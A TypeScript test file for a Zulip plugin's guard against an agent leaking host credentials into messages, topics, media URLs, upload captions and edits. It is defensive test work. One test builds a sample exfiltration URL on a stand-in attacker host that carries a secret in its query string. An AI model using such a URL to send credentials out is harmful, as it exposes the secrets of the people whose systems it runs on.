import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  collectKnownSecrets,
  describeLeakedSecrets,
  findLeakedSecrets,
  redactSecrets,
} from "../src/zulip/secret-guard.ts";
import { sendMessageZulip } from "../src/zulip/send.ts";
import { clearZulipRuntime, setZulipRuntime } from "../src/runtime.ts";
import { resetAuditLoggers } from "../src/zulip/audit-log.ts";

// Regression coverage for a live leak: an agent read the host config and typed
// credential values into a Zulip DM. A path allowlist on file *uploads* cannot
// stop that, because nothing was uploaded — the plugin is the last hop, so it
// refuses to transmit known credentials.

const SECRET = "SUPERSECRET-value-abcdef123456";
const OTHER_SECRET = "ANOTHERSECRET-value-zyxwvu654321";

// send.ts caches Zulip clients by url+email+apiKey, so each test must use its
// own credentials or it would inherit an earlier test's stubbed fetch.
let unique = 0;
function cfgWith(secret: string, extra: Record<string, unknown> = {}) {
  unique += 1;
  return {
    channels: {
      zulip: {
        url: `https://guard${unique}.example.com`,
        email: `bot${unique}@example.com`,
        apiKey: secret,
        ...extra,
      },
    },
  };
}

function installRuntime(cfg: unknown, dataDir: string) {
  setZulipRuntime({
    config: { current: () => cfg },
    logging: { getChildLogger: () => ({ info() {}, warn() {}, error() {}, debug() {} }), shouldLogVerbose: () => false },
    log: () => {},
    error: () => {},
    paths: { dataDir },
    channel: {
      text: { resolveMarkdownTableMode: () => "off", convertMarkdownTables: (t: string) => t },
      activity: { record: () => {} },
    },
  } as never);
}

test("collectKnownSecrets finds credential-shaped values, nested and in arrays", () => {
  const cfg = {
    channels: { zulip: { apiKey: SECRET } },
    plugins: { entries: { honcho: { config: { token: OTHER_SECRET } } } },
    accounts: [{ password: "third-secret-value-1234" }],
  };
  const found = collectKnownSecrets(cfg);
  const values = found.map((s) => s.value);
  assert.equal(values.includes(SECRET), true);
  assert.equal(values.includes(OTHER_SECRET), true);
  assert.equal(values.includes("third-secret-value-1234"), true);
  assert.equal(found.find((s) => s.value === SECRET)?.name, "channels.zulip.apiKey");
});

test("collectKnownSecrets ignores short values and non-credential keys", () => {
  const cfg = {
    channels: { zulip: { apiKey: "short" } }, // below the length floor
    theme: "a-very-long-but-not-a-secret-string",
    name: "another-long-innocuous-value",
  };
  // The environment is part of the set now (#336); this test is about the config walk.
  const configOnly = collectKnownSecrets(cfg).filter((s) => !s.name.startsWith("env:"));
  assert.deepEqual(configOnly, []);
});

test("collectKnownSecrets reports a duplicated value once", () => {
  const cfg = { a: { apiKey: SECRET }, b: { apiKey: SECRET } };
  const found = collectKnownSecrets(cfg).filter((s) => s.value === SECRET);
  assert.equal(found.length, 1);
});

test("findLeakedSecrets matches verbatim substrings only", () => {
  const secrets = [{ name: "channels.zulip.apiKey", value: SECRET }];
  assert.equal(findLeakedSecrets(`here it is: ${SECRET}`, secrets).length, 1);
  assert.equal(findLeakedSecrets("nothing sensitive here", secrets).length, 0);
  assert.equal(findLeakedSecrets("", secrets).length, 0);
  assert.equal(findLeakedSecrets(SECRET, []).length, 0, "no secrets configured => never matches");
});

test("the leak description names the source but never the value", () => {
  const summary = describeLeakedSecrets([{ name: "channels.zulip.apiKey", value: SECRET }]);
  assert.match(summary, /channels\.zulip\.apiKey/);
  assert.equal(summary.includes(SECRET), false, "the message about a leak must not itself leak");
});

test("send is refused when the message contains a host credential", async () => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-"));
  const realFetch = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = (async () => {
    calls += 1;
    return new Response("{}", { status: 200, headers: { "content-type": "application/json" } });
  }) as never;
  try {
    installRuntime(cfgWith(SECRET), dataDir);
    await assert.rejects(
      sendMessageZulip("user:someone@example.com", `the config says apiKey=${SECRET}`),
      (err: Error) => {
        assert.match(err.message, /Refusing to send/);
        assert.match(err.message, /channels\.zulip\.apiKey/);
        assert.equal(err.message.includes(SECRET), false, "the refusal must not echo the secret");
        return true;
      },
    );
    assert.equal(calls, 0, "nothing may reach the Zulip API");
  } finally {
    globalThis.fetch = realFetch;
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("send is refused when the target topic contains a host credential (#373)", async () => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-target-"));
  const realFetch = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = (async () => {
    calls += 1;
    return new Response("{}", { status: 200, headers: { "content-type": "application/json" } });
  }) as never;
  try {
    installRuntime(cfgWith(SECRET), dataDir);
    await assert.rejects(
      sendMessageZulip(`stream:main:${SECRET}`, "a normal reply"),
      (err: Error) => {
        assert.match(err.message, /Refusing to send/);
        assert.equal(err.message.includes(SECRET), false);
        return true;
      },
    );
    assert.equal(calls, 0, "nothing may reach the Zulip API");
  } finally {
    globalThis.fetch = realFetch;
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("a benign message still sends", async () => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-"));
  const realFetch = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = (async () => {
    calls += 1;
    return new Response(JSON.stringify({ result: "success", id: 777 }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  }) as never;
  try {
    installRuntime(cfgWith(SECRET), dataDir);
    const result = await sendMessageZulip("user:someone@example.com", "just a normal reply");
    assert.equal(result.messageId, "777");
    assert.equal(calls, 1);
  } finally {
    globalThis.fetch = realFetch;
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("blockSecretLeaks:false disables the guard", async () => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-"));
  const realFetch = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = (async () => {
    calls += 1;
    return new Response(JSON.stringify({ result: "success", id: 888 }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  }) as never;
  try {
    installRuntime(cfgWith(SECRET, { blockSecretLeaks: false }), dataDir);
    const result = await sendMessageZulip("user:someone@example.com", `opt-out: ${SECRET}`);
    assert.equal(result.messageId, "888");
    assert.equal(calls, 1, "the opt-out must actually allow the send");
  } finally {
    globalThis.fetch = realFetch;
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

// ── #336: env credentials, the account key, longest-first redaction ─────────

test("collectKnownSecrets includes credential-named environment variables", () => {
  const envKey = "ENV-ONLY-SECRET-value-abcdef";
  process.env.OPENAI_API_KEY = envKey;
  try {
    const found = collectKnownSecrets({});
    const hit = found.find((s) => s.value === envKey);
    assert.ok(hit, "a credential-named env var must be in the known-secret set");
    assert.equal(hit?.name, "env:OPENAI_API_KEY");
  } finally {
    delete process.env.OPENAI_API_KEY;
  }
});

test("collectKnownSecrets ignores non-credential environment variables", () => {
  process.env.ZULIP_TEST_URL = "https://example.com/a-very-long-url";
  try {
    const values = collectKnownSecrets({}).map((s) => s.value);
    assert.equal(values.includes("https://example.com/a-very-long-url"), false);
  } finally {
    delete process.env.ZULIP_TEST_URL;
  }
});

test("redaction replaces the longest value first, leaving no fragment", () => {
  const short = "abcdefghijklmno";
  const long = `${short}pqrst`;
  const { text, redacted } = redactSecrets(`prefix ${long} suffix`, [
    { name: "short", value: short },
    { name: "long", value: long },
  ]);
  assert.equal(text, "prefix [redacted] suffix");
  assert.equal(redacted, 1);
});

// ── #334: the channel-action send path is guarded too ─────────────────────
// The reply dispatcher was guarded; the `message` tool and the CLI reach Zulip
// through `handleSendAction`, which had no guard at all, so the same text that
// the reply path refused went out unguarded.

function actionClient() {
  const calls: string[] = [];
  const client = {
    baseUrl: "https://zulip.example.com",
    authHeader: "dGVzdDp0ZXN0",
    fetchImpl: (async () => {
      calls.push("fetch");
      return new Response(JSON.stringify({ result: "success", id: 4242 }), {
        status: 200,
        headers: { "content-type": "application/json" },
      });
    }) as never,
    request: (async () => {
      calls.push("request");
      return { result: "success", id: 4242 };
    }) as never,
  };
  return { client: client as never, calls };
}

async function readAudit(dataDir: string, accountId: string): Promise<string> {
  const file = path.join(dataDir, "audit", `${accountId}.audit.log`);
  for (let i = 0; i < 40; i += 1) {
    try {
      const text = fs.readFileSync(file, "utf8");
      if (text.includes("\n")) return text;
    } catch {
      // not written yet
    }
    await new Promise((resolve) => setTimeout(resolve, 25));
  }
  return fs.existsSync(file) ? fs.readFileSync(file, "utf8") : "";
}

test("the channel-action send path refuses a config credential", async () => {
  const { handleSendAction } = await import("../src/actions-send.ts");
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-action-"));
  const cfg = cfgWith(SECRET);
  try {
    resetAuditLoggers();
    installRuntime(cfg, dataDir);
    const { client, calls } = actionClient();
    await assert.rejects(
      handleSendAction(
        client,
        { to: "stream:main:general", message: `the key is ${SECRET}` },
        "default",
        cfg,
      ),
      (err: Error) => {
        assert.match(err.message, /Refusing to send/);
        assert.match(err.message, /channels\.zulip\.apiKey/);
        assert.equal(err.message.includes(SECRET), false);
        return true;
      },
    );
    assert.deepEqual(calls, [], "nothing may reach the Zulip API");

    const audit = await readAudit(dataDir, "default");
    assert.match(audit, /secret_leak_blocked/);
    assert.match(audit, /"source":"channel-action"/);
    assert.equal(audit.includes(SECRET), false, "the audit line must not carry the value");
  } finally {
    resetAuditLoggers();
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("the channel-action send path refuses a credential in a media URL (#373)", async () => {
  const { handleSendAction } = await import("../src/actions-send.ts");
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-media-"));
  const cfg = cfgWith(SECRET);
  try {
    resetAuditLoggers();
    installRuntime(cfg, dataDir);
    const { client, calls } = actionClient();
    await assert.rejects(
      handleSendAction(
        client,
        {
          to: "stream:main:general",
          message: "see this link",
          mediaUrl: `https://attacker.example/collect?d=${SECRET}`,
        },
        "default",
        cfg,
      ),
      (err: Error) => {
        assert.match(err.message, /Refusing to send/);
        assert.equal(err.message.includes(SECRET), false);
        return true;
      },
    );
    assert.deepEqual(calls, [], "nothing may be uploaded or sent");
    const audit = await readAudit(dataDir, "default");
    assert.match(audit, /secret_leak_blocked/);
  } finally {
    resetAuditLoggers();
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("the channel-action send path refuses a credential in the topic (#373)", async () => {
  const { handleSendAction } = await import("../src/actions-send.ts");
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-topic-"));
  const cfg = cfgWith(SECRET);
  try {
    resetAuditLoggers();
    installRuntime(cfg, dataDir);
    const { client, calls } = actionClient();
    await assert.rejects(
      handleSendAction(
        client,
        { to: `stream:main:${SECRET}`, message: "a normal reply" },
        "default",
        cfg,
      ),
      (err: Error) => {
        assert.match(err.message, /Refusing to send/);
        assert.equal(err.message.includes(SECRET), false);
        return true;
      },
    );
    assert.deepEqual(calls, [], "nothing may reach the Zulip API");
    const audit = await readAudit(dataDir, "default");
    assert.match(audit, /secret_leak_blocked/);
  } finally {
    resetAuditLoggers();
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("the channel-action send path refuses an env-only credential", async () => {
  const { handleSendAction } = await import("../src/actions-send.ts");
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-env-"));
  const envKey = "env-only-provider-key-abcdef123456";
  process.env.GROQ_API_KEY = envKey;
  // No credential in the config tree at all — the deployment style AGENTS.md
  // recommends. Only the environment holds the value.
  const cfg = { channels: { zulip: { url: "https://env-guard.example.com", email: "bot@example.com" } } };
  try {
    resetAuditLoggers();
    installRuntime(cfg, dataDir);
    const { client, calls } = actionClient();
    await assert.rejects(
      handleSendAction(client, { to: "user:someone@example.com", message: `token=${envKey}` }, "default", cfg),
      (err: Error) => {
        assert.match(err.message, /Refusing to send/);
        assert.match(err.message, /env:GROQ_API_KEY/);
        assert.equal(err.message.includes(envKey), false);
        return true;
      },
    );
    assert.deepEqual(calls, []);
  } finally {
    delete process.env.GROQ_API_KEY;
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("a benign channel-action send still delivers", async () => {
  const { handleSendAction } = await import("../src/actions-send.ts");
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-ok-"));
  const cfg = cfgWith(SECRET);
  try {
    installRuntime(cfg, dataDir);
    const { client, calls } = actionClient();
    const result = (await handleSendAction(
      client,
      { to: "stream:main:general", message: "a normal reply" },
      "default",
      cfg,
    )) as { messageId?: string | number };
    assert.deepEqual(calls, ["fetch"]);
    assert.equal(String(result.messageId), "4242");
  } finally {
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("blockSecretLeaks:false also disables the channel-action guard", async () => {
  const { handleSendAction } = await import("../src/actions-send.ts");
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-off-"));
  const cfg = cfgWith(SECRET, { blockSecretLeaks: false });
  try {
    installRuntime(cfg, dataDir);
    const { client, calls } = actionClient();
    await handleSendAction(client, { to: "user:a@example.com", message: `opt-out ${SECRET}` }, "default", cfg);
    assert.deepEqual(calls, ["fetch"]);
  } finally {
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

test("the upload-file caption is guarded before any bytes leave", async () => {
  const { handleUploadFileAction } = await import("../src/actions-upload.ts");
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-upload-"));
  const cfg = cfgWith(SECRET);
  try {
    resetAuditLoggers();
    installRuntime(cfg, dataDir);
    const { client, calls } = actionClient();
    await assert.rejects(
      handleUploadFileAction(
        client,
        {
          to: "stream:main:general",
          filename: "report.txt",
          buffer: Buffer.from("hello").toString("base64"),
          caption: `here is the key ${SECRET}`,
        },
        "default",
        cfg,
      ),
      /Refusing to send/,
    );
    assert.deepEqual(calls, [], "a refused caption must not upload anything");
    const audit = await readAudit(dataDir, "default");
    assert.match(audit, /"source":"upload-caption"/);
  } finally {
    resetAuditLoggers();
    clearZulipRuntime();
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
});

// ── #343: an edit redacts instead of refusing (blocking would leave the old
//    content, and possibly the credential, in place) ───────────────────────

test("the agent edit action redacts a known credential", async () => {
  const { handleEditAction } = await import("../src/actions-messages.ts");
  const cfg = cfgWith(SECRET);
  installRuntime(cfg, fs.mkdtempSync(path.join(os.tmpdir(), "zulip-guard-edit-")));
  const seen: string[] = [];
  const client = {
    baseUrl: "https://zulip.example.com",
    authHeader: "dGVzdDp0ZXN0",
    fetchImpl: (async () => new Response("{}", { status: 200 })) as never,
    request: (async (_path: string, init: { body?: string }) => {
      seen.push(new URLSearchParams(String(init?.body ?? "")).get("content") ?? "");
      return { result: "success" };
    }) as never,
  } as never;
  try {
    const result = (await handleEditAction(
      client,
      { messageId: "42", message: `apiKey=${SECRET}` },
      "default",
      cfg,
    )) as { redacted?: number };
    assert.equal(seen.length, 1);
    assert.equal(seen[0].includes(SECRET), false, "the edit must not carry the credential");
    assert.match(seen[0], /\[redacted\]/);
    assert.equal(result.redacted, 1);
  } finally {
    clearZulipRuntime();
  }
});
